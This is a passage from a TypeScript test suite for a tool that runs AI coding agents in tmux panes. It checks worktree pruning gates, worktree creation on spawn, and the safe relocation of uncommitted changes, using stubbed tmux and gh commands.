    const over = Array.from({ length: 501 }, (_, i) => join(root, `p${i}`));

    const res = await post(internals, { paths: over });
    const body = (await res.json()) as { error: string };

    expect(res.status).toBe(400);
    expect(body.error).toContain("501");
    expect(body.error).toContain("500");
  });

  it("rejects an over-cap allowEndIdle list too", async () => {
    const { repo, worktree } = makePruneFixture();
    const { internals } = serverFor(repo);
    const over = Array.from({ length: 501 }, (_, i) => join(root, `p${i}`));

    const res = await post(internals, {
      paths: [worktree],
      allowEndIdle: over,
    });
    const body = (await res.json()) as { error: string };

    expect(res.status).toBe(400);
    expect(body.error).toContain("allowEndIdle");
    expect(body.error).toContain("501");
    expect(existsSync(worktree)).toBe(true);
  });

  /**
   * A `gh` on PATH reporting a MERGED PR at this worktree's tip, which is what
   * `selectPRForBranch` demands as proof and the only thing that offers a
   * worktree an agent lives in. Returns the PATH restore.
   */
  function withMergedPR(worktree: string): () => void {
    const head = Bun.spawnSync(["git", "-C", worktree, "rev-parse", "HEAD"], {
      env: GIT_FIXTURE_ENV,
      stdout: "pipe",
      stderr: "pipe",
    })
      .stdout.toString()
      .trim();
    const binDir = join(root, "fakebin");
    mkdirSync(binDir, { recursive: true });
    writeFileSync(
      join(binDir, "gh"),
      "#!/bin/bash\n" +
        // The daemon's open-PR resolver asks with `--state open`; only the
        // `--state all` lookup should see the merged PR.
        'for a in "$@"; do [ "$a" = "open" ] && { echo "[]"; exit 0; }; done\n' +
        `cat <<'JSON'\n${JSON.stringify([
          {
            number: 3,
            url: "https://github.com/o/r/pull/3",
            state: "MERGED",
            isCrossRepository: false,
            headRefOid: head,
          },
        ])}\nJSON\n`,
      { mode: 0o755 },
    );
    const originalPath = process.env.PATH;
    process.env.PATH = `${binDir}:${originalPath}`;
    return () => {
      process.env.PATH = originalPath;
    };
  }

  /**
   * The end-idle gate at the endpoint (#175). A worktree whose only session
   * is idle IS offered once `gh` says its PR merged, so the request that acts
   * on it must carry a second opt-in: removing it ends that session, which
   * selecting a row does not agree to.
   *
   * Only the refusal is driven here, deliberately. Letting the run proceed
   * would reach `runPrune`'s real `closePane`, and the endpoint injects no
   * seam for it, so the test would send `tmux kill-pane` at whatever `%1`
   * happens to be on the developer's own tmux server. The removal side is
   * covered against injected seams in worktree-prune.test.ts.
   */
  it("refuses a candidate whose idle session was not opted in, without a 409", async () => {
    const { worktree } = makePruneFixture();
    const restore = withMergedPR(worktree);
    try {
      // The session lives IN the worktree, and a fresh pane-tracked session
      // is idle, which is exactly the row the gate offers.
      const { internals } = serverFor(worktree);

      const listed = await internals.handleRequest(
        new Request("http://127.0.0.1:2269/worktrees/prune-candidates"),
      );
      const scan = (await listed.json()) as {
        candidates: Array<{ path: string; sessions: unknown[] }>;
      };
      const offered = scan.candidates.find(
        (c) => c.path === realpathSync(worktree),
      );
      expect(offered?.sessions).toHaveLength(1);

      const res = await post(internals, { paths: [worktree] });
      const body = (await res.json()) as {
        outcomes: Array<{ removed: boolean; error?: string }>;
      };

      // A refusal from inside the run, not a 409: the path IS currently
      // removable, it just needs the consent the request did not carry.
      expect(res.status).toBe(200);
      expect(body.outcomes[0]?.removed).toBe(false);
      expect(body.outcomes[0]?.error).toContain("idle agent session");
      expect(existsSync(worktree)).toBe(true);
    } finally {
      restore();
    }
  });

  /**
   * The endpoint's own `liveSession` supplier, which every test that reaches
   * the gate elsewhere replaces with a stub. It fails OPEN if it ever stops
   * resolving — an `undefined` answer means "the daemon no longer has this
   * session", and the run proceeds without signalling anything — so a broken
   * wiring would go unnoticed rather than break a test.
   *
   * Driven under `dryRun`, which reports the pid the real run would signal
   * and touches nothing: no process, no pane, no directory. A supplier that
   * answered `undefined` would report a session with no pid instead.
   */
  it("resolves the live session, pid included, through its own supplier", async () => {
    const { worktree } = makePruneFixture();
    const restore = withMergedPR(worktree);
    try {
      const ctx = createServer();
      ctx.manager.createPaneTrackedSession({
        agentType: "claude",
        paneId: "%1",
        cwd: worktree,
        pid: 4242,
      });

      const res = await post(ctx.internals, {
        paths: [worktree],
        allowEndIdle: [worktree],
        dryRun: true,
      });
      const body = (await res.json()) as {
        outcomes: Array<{
          removed: boolean;
          steps: Array<{ step: string; detail: string }>;
        }>;
      };

      const stop = body.outcomes[0]?.steps.find(
        (s) => s.step === "would stop agent",
      );
      expect(stop?.detail).toContain("pid 4242");
      expect(existsSync(worktree)).toBe(true);
    } finally {
      restore();
    }
  });

  it("rejects an over-cap allowDirty list too, not just paths", async () => {
    const { repo, worktree } = makePruneFixture();
    const { internals } = serverFor(repo);
    const over = Array.from({ length: 501 }, (_, i) => join(root, `p${i}`));

    const res = await post(internals, {
      paths: [worktree],
      allowDirty: over,
    });
    const body = (await res.json()) as { error: string };

    expect(res.status).toBe(400);
    expect(body.error).toContain("501");
    expect(existsSync(worktree)).toBe(true);
  });

  it("accepts a path list exactly at the cap", async () => {
    const { repo } = makePruneFixture();
    const { internals } = serverFor(repo);
    const atCap = Array.from({ length: 500 }, (_, i) => join(root, `p${i}`));

    const res = await post(internals, { paths: atCap });
    const body = (await res.json()) as { error?: string };

    // Not the cap rejection; it proceeds to the normal "not currently
    // removable" refusal for these made-up paths instead.
    expect(res.status).not.toBe(400);
    expect(body.error ?? "").not.toContain("the limit is");
  });

  // Occupancy is the removal gate, and it is read off git: which checkout a
  // session's directory is in. A session git does not place falls out of
  // that map, and the worktree it is working in reads as unoccupied.
  describe("when git cannot say which worktree a session is in", () => {
    /** A working paneless agent in `cwd`. Nothing else gates the merged
     *  worktree, so it is the session alone that keeps it off the list. */
    function agentIn(cwd: string) {
      const ctx = createServer();
      ctx.manager.createBackgroundSession({
        daemonShort: "held",
        pid: null,
        cwd,
        logPath: null,
        version: null,
        status: "working",
        attentionType: null,
        pendingTool: null,
        lastPrompt: null,
        lastActivityAt: null,
      });
      return ctx;
    }

    async function scan(internals: ServerInternals, repo: string) {
      const res = await internals.handleRequest(
        new Request(
          `http://127.0.0.1:2269/worktrees/prune-candidates?repo=${encodeURIComponent(repo)}`,
        ),
      );
      expect(res.status).toBe(200);
      return (await res.json()) as {
        candidates: Array<{ path: string }>;
        skipped: Array<{
          path: string;
          repoRoot: string;
          branch: string | null;
          reason: string;
        }>;
      };
    }

    /** Make git's read for `cwd` hang, settling only when the lookup gives
     *  up on it (as the real read does), or fail outright. */
    function breakGitFor(
      internals: ServerInternals,
      cwd: string,
      how: "hang" | "fail",
    ): () => void {
      const read = internals.readGitInfo;
      const timeout = internals.gitInfoTimeoutMs;
      internals.gitInfoTimeoutMs = 50;
      internals.readGitInfo = (dir, signal) => {
        if (dir !== cwd) return read.call(internals, dir, signal);
        if (how === "fail") return Promise.reject(new Error("spawn failed"));
        return unansweredRead(signal);
      };
      return () => {
        internals.readGitInfo = read;
        internals.gitInfoTimeoutMs = timeout;
      };
    }

    it("keeps an occupied worktree off the list while git does not answer for its agent", async () => {
      const { repo, worktree } = makePruneFixture();
      const { internals } = agentIn(worktree);
      expect((await scan(internals, repo)).skipped).toContainEqual({
        path: realpathSync(worktree),
        repoRoot: realpathSync(repo),
        branch: "feat/done",
        reason: "an agent is working here",
      });

      internals.gitInfoCache.clear();
      breakGitFor(internals, worktree, "hang");
      const held = await scan(internals, repo);

      expect(held.candidates.map((c) => c.path)).not.toContain(
        realpathSync(worktree),
      );
      expect(held.skipped).toContainEqual(
        expect.objectContaining({
          path: realpathSync(worktree),
          reason: expect.stringContaining("git did not answer"),
        }),
      );
      // The removal re-derives the scan, so it refuses too.
      const res = await post(internals, { paths: [worktree], repo });
      expect(res.status).toBe(409);
      expect(existsSync(worktree)).toBe(true);
    });

    it("keeps it off the list when git cannot be run for its agent at all", async () => {
      const { repo, worktree } = makePruneFixture();
      const { internals } = agentIn(worktree);
      await scan(internals, repo);
      internals.gitInfoCache.clear();
      breakGitFor(internals, worktree, "fail");

      const held = await scan(internals, repo);

      expect(held.candidates.map((c) => c.path)).not.toContain(
        realpathSync(worktree),
      );
      expect(held.skipped).toContainEqual(
        expect.objectContaining({ path: realpathSync(worktree) }),
      );
    });

    // Display enrichment takes a cached timeout for an answer, so the rows
    // stop waiting on a hung git. The gate does not: it asks git again.
    it("asks git again when a timeout is all the cache has, and gates on its answer", async () => {
      const { repo, worktree } = makePruneFixture();
      const { internals } = agentIn(worktree);
      await scan(internals, repo);
      internals.gitInfoCache.clear();
      const restore = breakGitFor(internals, worktree, "hang");
      expect((await internals.getGitInfo(worktree)).mainRepoRoot).toBeNull();
      restore();

      expect((await scan(internals, repo)).skipped).toContainEqual(
        expect.objectContaining({
          path: realpathSync(worktree),
          reason: "an agent is working here",
        }),
      );
    });

    // git answers, but for no checkout: the agent's directory inside the
    // worktree is gone. Where it is still says which worktree it holds.
    it("counts an agent whose directory inside the worktree no longer exists", async () => {
      const { repo, worktree } = makePruneFixture();
      const { internals } = agentIn(join(worktree, "build"));

      expect((await scan(internals, repo)).skipped).toContainEqual(
        expect.objectContaining({
          path: realpathSync(worktree),
          reason: "an agent is working here",
        }),
      );
    });
  });
});

/**
 * `POST /spawn` with a worktree destination.
 *
 * tmux is stubbed but git is NOT: the whole point of the endpoint half is
 * that a real worktree exists at a real path before the pane is created, and
 * a stubbed git would assert nothing about that. Non-tmux commands therefore
 * pass through to the real `Bun.spawn`.
 */
describe("POST /spawn with a worktree", () => {
  let root: string;

  /**
   * `failWith` makes every tmux call exit non-zero with that stderr, which is
   * the only failure the handler can still hit AFTER the worktree exists: the
   * agent, the command and the placement are all resolved before it now, so
   * nothing cheaper than tmux reaches the note.
   */
  function withTmuxOnlyStub(options: { failWith?: string } = {}) {
    const original = Bun.spawn;
    const argv: string[][] = [];
    Bun.spawn = ((spawned: string[], opts?: unknown) => {
      if (spawned[0] !== "tmux") {
        return (original as (a: string[], b?: unknown) => unknown)(
          spawned,
          opts,
        );
      }
      argv.push(spawned);
      return {
        exited: Promise.resolve(options.failWith === undefined ? 0 : 1),
        stdout: new Blob(["%99\n"]).stream(),
        stderr: new Blob([options.failWith ?? ""]).stream(),
      };
    }) as unknown as typeof Bun.spawn;
    return { argv, restore: () => (Bun.spawn = original) };
  }

  /** Local branch names in a fixture repo, for leak assertions. */
  function localBranches(repo: string): string {
    const proc = Bun.spawnSync(
      ["git", "-C", repo, "branch", "--list", "--format=%(refname:short)"],
      { env: GIT_FIXTURE_ENV, stdout: "pipe", stderr: "pipe" },
    );
    if (proc.exitCode !== 0) {
      throw new Error(`git branch --list failed: ${proc.stderr.toString()}`);
    }
    return proc.stdout.toString();
  }

  function makeRepo(): string {
    root = mkdtempSync(join(realpathSync(tmpdir()), "ccmux-spawn-wt-"));
    const repo = join(root, "repo");
    mkdirSync(repo, { recursive: true });
    runFixtureGit(root, "init", "--initial-branch=main", repo);
    writeFileSync(join(repo, "README.md"), "hi\n");
    runFixtureGit(repo, "add", "README.md");
    runFixtureGit(repo, "commit", "-m", "init");
    return repo;
  }

  async function spawnInto(
    internals: ServerInternals,
    body: Record<string, unknown>,
  ): Promise<Response> {
    return internals.handleRequest(
      new Request("http://127.0.0.1:2269/spawn", {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify(body),
      }),
    );
  }

  afterEach(() => {
    if (root) rmSync(root, { recursive: true, force: true });
  });

  for (const path of ["{name}", ".git/wt/{name}", "{name}/src"]) {
    it(`refuses unsafe path ${path} before setup`, async () => {
      const repo = makeRepo();
      const excludePath = join(repo, ".git", "info", "exclude");
      const before = readFileSync(excludePath, "utf8");
      const prefs = spyOn(preferences, "getPreferences").mockResolvedValue({
        worktree: { path },
      });
      const { internals } = createServer();
      const tmux = withTmuxOnlyStub();
      try {
        const response = await spawnInto(internals, {
          agent: "claude",
          cwd: repo,
          worktree: { name: "unsafe" },
        });
        expect(response.status).toBe(400);
        expect(localBranches(repo).trim()).toBe("main");
        expect(readFileSync(excludePath, "utf8")).toBe(before);
        expect(existsSync(join(repo, ".git", "wt"))).toBe(false);
      } finally {
        prefs.mockRestore();
        tmux.restore();
      }
    });
  }

  it("creates the worktree and spawns the pane in it", async () => {
    const repo = makeRepo();
    const { internals } = createServer();
    const tmux = withTmuxOnlyStub();
    try {
      const res = await spawnInto(internals, {
        agent: "claude",
        cwd: repo,
        worktree: { name: "fix-thing" },
      });
      const body = (await res.json()) as {
        worktree?: {
          path: string;
          name: string;
          branch: string;
          created: boolean;
        };
      };

      expect(res.status).toBe(200);
      expect(body.worktree?.name).toBe("fix-thing");
      expect(body.worktree?.created).toBe(true);
      expect(existsSync(body.worktree!.path)).toBe(true);
      // The contract that matters: the pane was opened in the worktree, not
      // in the cwd the request named.
      const paneArgv = tmux.argv.find((a) => a.includes("-c"));
      expect(paneArgv?.[paneArgv.indexOf("-c") + 1]).toBe(body.worktree!.path);
    } finally {
      tmux.restore();
    }
  });

  it("derives the name from the prompt when none is given", async () => {
    const repo = makeRepo();
    const { internals } = createServer();
    const tmux = withTmuxOnlyStub();
    try {
      const res = await spawnInto(internals, {
        agent: "claude",
        cwd: repo,
        prompt: "fix sidebar flicker on resize",
        worktree: {},
      });
      const body = (await res.json()) as { worktree?: { name: string } };

      expect(body.worktree?.name).toBe("fix-sidebar-flicker");
    } finally {
      tmux.restore();
    }
  });

  it("rejects a worktree request with neither a name nor a prompt", async () => {
    const repo = makeRepo();
    const { internals } = createServer();
    const tmux = withTmuxOnlyStub();
    try {
      const res = await spawnInto(internals, {
        agent: "claude",
        cwd: repo,
        worktree: {},
      });
      const body = (await res.json()) as { error: string };

      expect(res.status).toBe(400);
      expect(body.error).toContain("needs a name");
      // And no pane was opened for a request that could not be satisfied.
      expect(tmux.argv).toEqual([]);
    } finally {
      tmux.restore();
    }
  });

  it("rejects a worktree request outside a git repository", async () => {
    root = mkdtempSync(join(realpathSync(tmpdir()), "ccmux-spawn-nogit-"));
    const plain = join(root, "plain");
    mkdirSync(plain, { recursive: true });
    const { internals } = createServer();
    const tmux = withTmuxOnlyStub();
    try {
      const res = await spawnInto(internals, {
        agent: "claude",
        cwd: plain,
        worktree: { name: "nope" },
      });
      const body = (await res.json()) as { error: string };

      expect(res.status).toBe(400);
      expect(body.error).toContain("Not inside a git repository");
    } finally {
      tmux.restore();
    }
  });

  /**
   * The worktree is deliberately NOT rolled back when a later step fails, so
   * the error has to say it is there. Otherwise the user is left wondering
   * whether to clean it up by hand.
   */
  it("tells an explicitly named failed spawn that re-running reuses its checkout", async () => {
    const repo = makeRepo();
    const { internals } = createServer();
    const tmux = withTmuxOnlyStub({ failWith: "no space left for a window" });
    try {
      const failed = await spawnInto(internals, {
        agent: "claude",
        cwd: repo,
        worktree: { name: "kept" },
      });
      expect(failed.status).toBe(500);
      const body = (await failed.json()) as { error: string };
      expect(body.error).toContain("left in place");
      expect(body.error).toContain("re-running the same command will reuse it");
      expect(body.error).not.toContain("numbered sibling");
    } finally {
      tmux.restore();
    }
  });

  it("retries a failed derived spawn using its surviving checkout without creating a sibling", async () => {
    const repo = makeRepo();
    const prefs = spyOn(preferences, "getPreferences").mockResolvedValue({
      worktree: { path: "../space trees/{repo}.{name}" },
    });
    const { internals } = createServer();
    let tmux = withTmuxOnlyStub({ failWith: "no space left for a window" });
    try {
      const failed = await spawnInto(internals, {
        agent: "claude",
        cwd: repo,
        prompt: "fix sidebar flicker",
        worktree: {},
      });
      expect(failed.status).toBe(500);
      const body = (await failed.json()) as { error: string };
      expect(body.error).toContain("left in place");
      expect(body.error).toContain("re-running will create a numbered sibling");
      expect(body.error).not.toContain("will reuse it");
      const destination = body.error.match(/--cwd '([^']+)'/)?.[1];
      expect(destination).toBeDefined();
      if (!destination) return;
      writeFileSync(join(destination, "PENDING.txt"), "unfinished work\n");
      const branches = localBranches(repo);
      tmux.restore();
      tmux = withTmuxOnlyStub();
      const retry = await spawnInto(internals, {
        agent: "claude",
        cwd: destination,
      });
      expect(retry.status).toBe(200);
      expect(localBranches(repo)).toBe(branches);
      expect(readFileSync(join(destination, "PENDING.txt"), "utf8")).toBe(
        "unfinished work\n",
      );
      expect(
        (await runGit(destination, ["branch", "--show-current"])).stdout.trim(),
      ).toBe("fix-sidebar-flicker");
    } finally {
      prefs.mockRestore();
      tmux.restore();
    }
  });

  it("does not mention a worktree when one was merely opened", async () => {
    const repo = makeRepo();
    const { internals } = createServer();
    const ok = withTmuxOnlyStub();
    try {
      await spawnInto(internals, {
        agent: "claude",
        cwd: repo,
        worktree: { name: "reused" },
      });
    } finally {
      ok.restore();
    }
    const tmux = withTmuxOnlyStub({ failWith: "tmux is unhappy" });
    try {
      const res = await spawnInto(internals, {
        agent: "claude",
        cwd: repo,
        worktree: { name: "reused" },
      });
      const body = (await res.json()) as { error: string };

      expect(body.error).toContain("tmux is unhappy");
      expect(body.error).not.toContain("was created");
    } finally {
      tmux.restore();
    }
  });

  /**
   * The validation the request fails on has to run BEFORE the worktree is
   * created, not after: a typo'd agent name that still costs the user a
   * checkout and a branch to clean up is the whole reason the ordering is
   * load-bearing rather than incidental.
   */
  it("creates nothing when the agent name is unknown", async () => {
    const repo = makeRepo();
    const { internals } = createServer();
    const tmux = withTmuxOnlyStub();
    try {
      const res = await spawnInto(internals, {
        agent: "no-such-agent",
        cwd: repo,
        worktree: { name: "never-made" },
      });
      const body = (await res.json()) as { error: string };

      expect(res.status).toBe(400);
      expect(body.error).toBe("Unknown agent: no-such-agent");
      expect(existsSync(join(repo, ".claude", "worktrees", "never-made"))).toBe(
        false,
      );
      expect(localBranches(repo)).not.toContain("never-made");
      expect(tmux.argv).toEqual([]);
    } finally {
      tmux.restore();
    }
  });

  it("spawns into the ordinary cwd when no worktree is requested", async () => {
    const repo = makeRepo();
    const { internals } = createServer();
    const tmux = withTmuxOnlyStub();
    try {
      const res = await spawnInto(internals, { agent: "claude", cwd: repo });
      const body = (await res.json()) as { worktree?: unknown };

      expect(res.status).toBe(200);
      expect(body.worktree).toBeUndefined();
      const paneArgv = tmux.argv.find((a) => a.includes("-c"));
      expect(paneArgv?.[paneArgv.indexOf("-c") + 1]).toBe(repo);
    } finally {
      tmux.restore();
    }
  });
});

/**
 * `POST /spawn` with `worktree.withChanges` — the endpoint half of issue #71.
 *
 * Real git again, and for a sharper reason than the plain worktree tests: the
 * contract is about where the user's uncommitted work ENDS UP, and only git
 * can answer that. tmux stays stubbed so no pane is ever opened.
 */
describe("POST /spawn moving changes into a worktree", () => {
  let root: string;

  function withTmuxOnlyStub() {
    const original = Bun.spawn;
    const argv: string[][] = [];
    Bun.spawn = ((spawned: string[], opts?: unknown) => {
      if (spawned[0] !== "tmux") {
        return (original as (a: string[], b?: unknown) => unknown)(
          spawned,
          opts,
        );
      }
      argv.push(spawned);
      return {
        exited: Promise.resolve(0),
        stdout: new Blob(["%99\n"]).stream(),
        stderr: new Blob([""]).stream(),
      };
    }) as unknown as typeof Bun.spawn;
    return { argv, restore: () => (Bun.spawn = original) };
  }

  /**
   * A checkout with one commit, a tracked edit and an untracked file.
   *
   * The identity is written to the repo's own config rather than passed as
   * env: the daemon spawns git itself, and `git stash` writes a commit, so a
   * machine with no ambient identity (CI) would fail inside the code under
   * test rather than in the fixture.
   */
  function makeDirtyRepo(): string {
    root = mkdtempSync(join(realpathSync(tmpdir()), "ccmux-spawn-move-"));
    const repo = join(root, "repo");
    mkdirSync(repo, { recursive: true });
    runFixtureGit(root, "init", "--initial-branch=main", repo);
    runFixtureGit(repo, "config", "user.email", "test@ccmux.invalid");
    runFixtureGit(repo, "config", "user.name", "ccmux test");
    // git's DEFAULT excludes path (`~/.config/git/ignore`) is read even with
    // GIT_CONFIG_GLOBAL neutered, because it is not a config value. These
    // fixtures turn on whether a path is ignored, so without this they would
    // pass or fail depending on whose machine ran them.
    runFixtureGit(repo, "config", "core.excludesFile", "/dev/null");
    writeFileSync(join(repo, "tracked.txt"), "original\n");
    runFixtureGit(repo, "add", "tracked.txt");
    runFixtureGit(repo, "commit", "-m", "init");
    writeFileSync(join(repo, "tracked.txt"), "edited\n");
    writeFileSync(join(repo, "new.txt"), "brand new\n");
    return repo;
  }

  /**
   * The source's uncommitted paths, minus `.claude/` — the directory the
   * worktree itself is created in, which git reports as untracked in the
   * source. That is a property of where worktrees live (issue #69), not of
   * the move, and it would otherwise mask the paths these tests are about.
   */
  function dirtyPaths(repo: string): string[] {
    const proc = Bun.spawnSync(["git", "-C", repo, "status", "--porcelain"], {
      env: GIT_FIXTURE_ENV,
      stdout: "pipe",
      stderr: "pipe",
    });
    return proc.stdout
      .toString()
      .split("\n")
      .map((line) => line.trim())
      .filter((line) => line !== "" && !line.endsWith(".claude/"));
  }

  function stashList(repo: string): string {
    const proc = Bun.spawnSync(["git", "-C", repo, "stash", "list"], {
      env: GIT_FIXTURE_ENV,
      stdout: "pipe",
      stderr: "pipe",
    });
    return proc.stdout.toString().trim();
  }

  async function spawnInto(
    internals: ServerInternals,
    body: Record<string, unknown>,
  ): Promise<Response> {
    return internals.handleRequest(
      new Request("http://127.0.0.1:2269/spawn", {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify(body),
      }),
    );
  }

  afterEach(() => {
    if (root) rmSync(root, { recursive: true, force: true });
  });

  it("relocates the work and starts the agent in the worktree", async () => {
    const repo = makeDirtyRepo();
    const { internals } = createServer();
    const tmux = withTmuxOnlyStub();
    try {
      const res = await spawnInto(internals, {
        agent: "claude",
        cwd: repo,
        worktree: { name: "moved", withChanges: true },
      });
      const body = (await res.json()) as {
        worktree?: { path: string; name: string };
        move?: {
          moved: number;
          source: string;
          untracked: { mode: string; files: string[] };
        };
      };

      expect(res.status).toBe(200);
      const path = body.worktree!.path;
      // The whole point: the changes are there and the source has none.
      expect(readFileSync(join(path, "tracked.txt"), "utf8")).toBe("edited\n");
      expect(existsSync(join(path, "new.txt"))).toBe(true);
      expect(readFileSync(join(repo, "tracked.txt"), "utf8")).toBe(
        "original\n",
      );
      expect(existsSync(join(repo, "new.txt"))).toBe(false);
      expect(dirtyPaths(repo)).toEqual([]);
      // And the backup was dropped, since the work is safely in the worktree.
      expect(stashList(repo)).toBe("");
      // `source` rides along because the CLI cannot derive it: on a `--fork`
      // spawn it is the forked session's checkout, resolved only here.
      expect(body.move).toEqual({
        moved: 1,
        source: repo,
        untracked: { mode: "move", files: ["new.txt"] },
      });
      // One worktree, and the agent started in it rather than in the source.
      const paneArgv = tmux.argv.find((a) => a.includes("-c"));
      expect(paneArgv?.[paneArgv.indexOf("-c") + 1]).toBe(path);
    } finally {
      tmux.restore();
    }
  });

  /**
   * The live-e2e finding. In a repo where ccmux made the FIRST worktree,
   * `.claude/` is untracked, so every later move saw the sibling checkouts as
   * work: `copy` physically duplicated them (a full recursive copy, `.git`
   * link file and all) and both modes counted them.
   *
   * The ordering is the subtle half. The move reads the source's status
   * BEFORE it creates anything, so an exclude written during creation would
   * arrive too late to affect this run's copy list.
   */
  it("does not treat a sibling worktree as work to move", async () => {
    const repo = makeDirtyRepo();
    // A worktree from an earlier spawn, added with raw git so the repo has
    // no exclude entry — exactly the state the live run found.
    const sibling = join(repo, ".claude", "worktrees", "earlier");
    runFixtureGit(repo, "worktree", "add", "-b", "earlier", sibling);
    writeFileSync(join(sibling, "SIBLING.txt"), "another agent's work\n");

    const { internals } = createServer();
    const tmux = withTmuxOnlyStub();
    try {
      const res = await spawnInto(internals, {
        agent: "claude",
        cwd: repo,
        worktree: { name: "second", withChanges: true, untracked: "copy" },
      });
      const body = (await res.json()) as {
        worktree?: { path: string };
        move?: { untracked: { files: string[] } };
      };

      expect(res.status).toBe(200);
      const dest = body.worktree!.path;
      // The genuine untracked file came across...
      expect(existsSync(join(dest, "new.txt"))).toBe(true);
      // ...and the sibling checkout did not, in any form.
      expect(existsSync(join(dest, ".claude", "worktrees", "earlier"))).toBe(
        false,
      );
      expect(existsSync(join(dest, ".claude", "worktrees"))).toBe(false);
      // And the count is only what actually moved.
      expect(body.move!.untracked.files).toEqual(["new.txt"]);
      // The sibling is untouched where it lives.
      expect(readFileSync(join(sibling, "SIBLING.txt"), "utf8")).toBe(
        "another agent's work\n",
      );
    } finally {
      tmux.restore();
    }
  });

  it("leaves the source's untracked files alone on copy", async () => {
    const repo = makeDirtyRepo();
    const { internals } = createServer();
    const tmux = withTmuxOnlyStub();
    try {
      const res = await spawnInto(internals, {
        agent: "claude",
        cwd: repo,
        worktree: { name: "copied", withChanges: true, untracked: "copy" },
      });
      const body = (await res.json()) as { worktree?: { path: string } };

      expect(res.status).toBe(200);
      expect(existsSync(join(body.worktree!.path, "new.txt"))).toBe(true);
      // The tracked edit moved; the untracked file exists in both places.
      expect(readFileSync(join(repo, "tracked.txt"), "utf8")).toBe(
        "original\n",
      );
      expect(dirtyPaths(repo)).toEqual(["?? new.txt"]);
    } finally {
      tmux.restore();
    }
  });

  it("refuses a checkout with nothing to move, and opens no pane", async () => {
    root = mkdtempSync(join(realpathSync(tmpdir()), "ccmux-spawn-clean-"));
    const repo = join(root, "repo");
    mkdirSync(repo, { recursive: true });
    runFixtureGit(root, "init", "--initial-branch=main", repo);
    writeFileSync(join(repo, "README.md"), "hi\n");
    runFixtureGit(repo, "add", "README.md");
    runFixtureGit(repo, "commit", "-m", "init");
    const { internals } = createServer();
    const tmux = withTmuxOnlyStub();
    try {
      const res = await spawnInto(internals, {
        agent: "claude",
        cwd: repo,
        worktree: { name: "empty-move", withChanges: true },
      });
      const body = (await res.json()) as { error: string; reason?: string };

      expect(res.status).toBe(400);
      expect(body.reason).toBe("nothing-to-move");
      expect(tmux.argv).toEqual([]);
      // Refused before anything was created, so there is nothing to clean up.
      expect(existsSync(join(repo, ".claude", "worktrees", "empty-move"))).toBe(
        false,
      );
    } finally {
      tmux.restore();
    }
  });

  /**
   * The failure the module's whole ordering exists for: the changes are
   * already stashed when creation refuses. No pane may be opened, and the
   * response has to name the stash entry, because that sha is the handle for
   * getting the work back by hand.
   */
  it("opens no pane and names the stash when the move fails", async () => {
    const repo = makeDirtyRepo();
    const { internals } = createServer();
    const tmux = withTmuxOnlyStub();
    try {
      const res = await spawnInto(internals, {
        agent: "claude",
        cwd: repo,
        worktree: {
          name: "doomed",
          base: "no-such-ref",
          withChanges: true,
        },
      });
      const body = (await res.json()) as {
        error: string;
        reason?: string;
        stashSha?: string;
        sourceRestored?: boolean;
      };

      expect(res.status).toBe(400);
      expect(body.reason).toBe("create-failed");
      expect(tmux.argv).toEqual([]);
      // The recovery handle, and it names a real entry.
      expect(body.stashSha).toMatch(/^[0-9a-f]{40}$/);
      expect(stashList(repo)).toContain("ccmux move-changes");
      // The changes are back where they started, so nothing was lost.
      expect(body.sourceRestored).toBe(true);
      expect(readFileSync(join(repo, "tracked.txt"), "utf8")).toBe("edited\n");
      expect(existsSync(join(repo, "new.txt"))).toBe(true);
    } finally {
      tmux.restore();
    }
  });

  /**
   * The move is the handler's first side effect, like the plain worktree
   * creation it replaces. A request that cannot be satisfied must not stash
   * the user's work on its way to a 400.
   */
  it("touches nothing when the request is refused first", async () => {
    const repo = makeDirtyRepo();
    const { internals } = createServer();
    const tmux = withTmuxOnlyStub();
    try {
      const res = await spawnInto(internals, {
        agent: "no-such-agent",
        cwd: repo,
        worktree: { name: "never-made", withChanges: true },
      });

      expect(res.status).toBe(400);
      expect(dirtyPaths(repo)).toContain("M tracked.txt");
      expect(stashList(repo)).toBe("");
      expect(tmux.argv).toEqual([]);
    } finally {
      tmux.restore();
    }
  });

  /**
   * The move is committed by the time tmux is asked for a pane, so a failure
   * here leaves the source clean and the work somewhere the caller never
   * named. A bare 500 would tell them the spawn failed and nothing else.
   */
  it("says where the work went when the pane fails after the move", async () => {
    const repo = makeDirtyRepo();
    const { internals } = createServer();
    const original = Bun.spawn;
    Bun.spawn = ((spawned: string[], opts?: unknown) => {
      if (spawned[0] !== "tmux") {
        return (original as (a: string[], b?: unknown) => unknown)(
          spawned,
          opts,
        );
      }
      return {
        exited: Promise.resolve(1),
        stdout: new Blob([""]).stream(),
        stderr: new Blob(["no server running\n"]).stream(),
      };
    }) as unknown as typeof Bun.spawn;
    try {
      const res = await spawnInto(internals, {
        agent: "claude",
        cwd: repo,
        worktree: { name: "moved", withChanges: true },
      });
      const body = (await res.json()) as {
        error: string;
        move?: { moved: number; source: string };
      };

      expect(res.status).toBe(500);
      // The move really did happen, so the failure has to account for it.
      expect(dirtyPaths(repo)).toEqual([]);
      expect(body.move?.moved).toBe(1);
      expect(body.move?.source).toBe(repo);
      expect(body.error).toContain("already moved");
      expect(body.error).toContain(join(".claude", "worktrees", "moved"));
    } finally {
      Bun.spawn = original;
    }
  });

  /**
   * A name that is already a worktree is refused BEFORE the stash, because
   * the move's rollback force-removes the worktree and there is no way to
   * tell git to take back only the part this run added. Refused up front,
   * nothing has been touched at all.
   */
  it("refuses a name that already exists, before touching anything", async () => {
    const repo = makeDirtyRepo();
    runFixtureGit(
      repo,
      "worktree",
      "add",
      "-b",
      "taken",
      join(repo, ".claude", "worktrees", "taken"),
    );
    // Somebody's uncommitted work, sitting in the worktree being asked for.
    const precious = join(
      repo,
      ".claude",
      "worktrees",
      "taken",
      "PRECIOUS.txt",
    );
    writeFileSync(precious, "hours of work\n");

    const { internals } = createServer();
    const tmux = withTmuxOnlyStub();
    try {
      const res = await spawnInto(internals, {
        agent: "claude",
        cwd: repo,
        worktree: { name: "taken", withChanges: true },
      });
      const body = (await res.json()) as { error: string; reason?: string };

      expect(res.status).toBe(400);
      expect(body.error).toContain("already exists");
      expect(body.error).toContain("fresh worktree");
      // Nothing happened: no pane, no stash, source still dirty, and the
      // existing worktree still has its work.
      expect(tmux.argv).toEqual([]);
      expect(stashList(repo)).toBe("");
      expect(dirtyPaths(repo)).toContain("M tracked.txt");
      expect(readFileSync(precious, "utf8")).toBe("hours of work\n");
    } finally {
      tmux.restore();
    }
  });

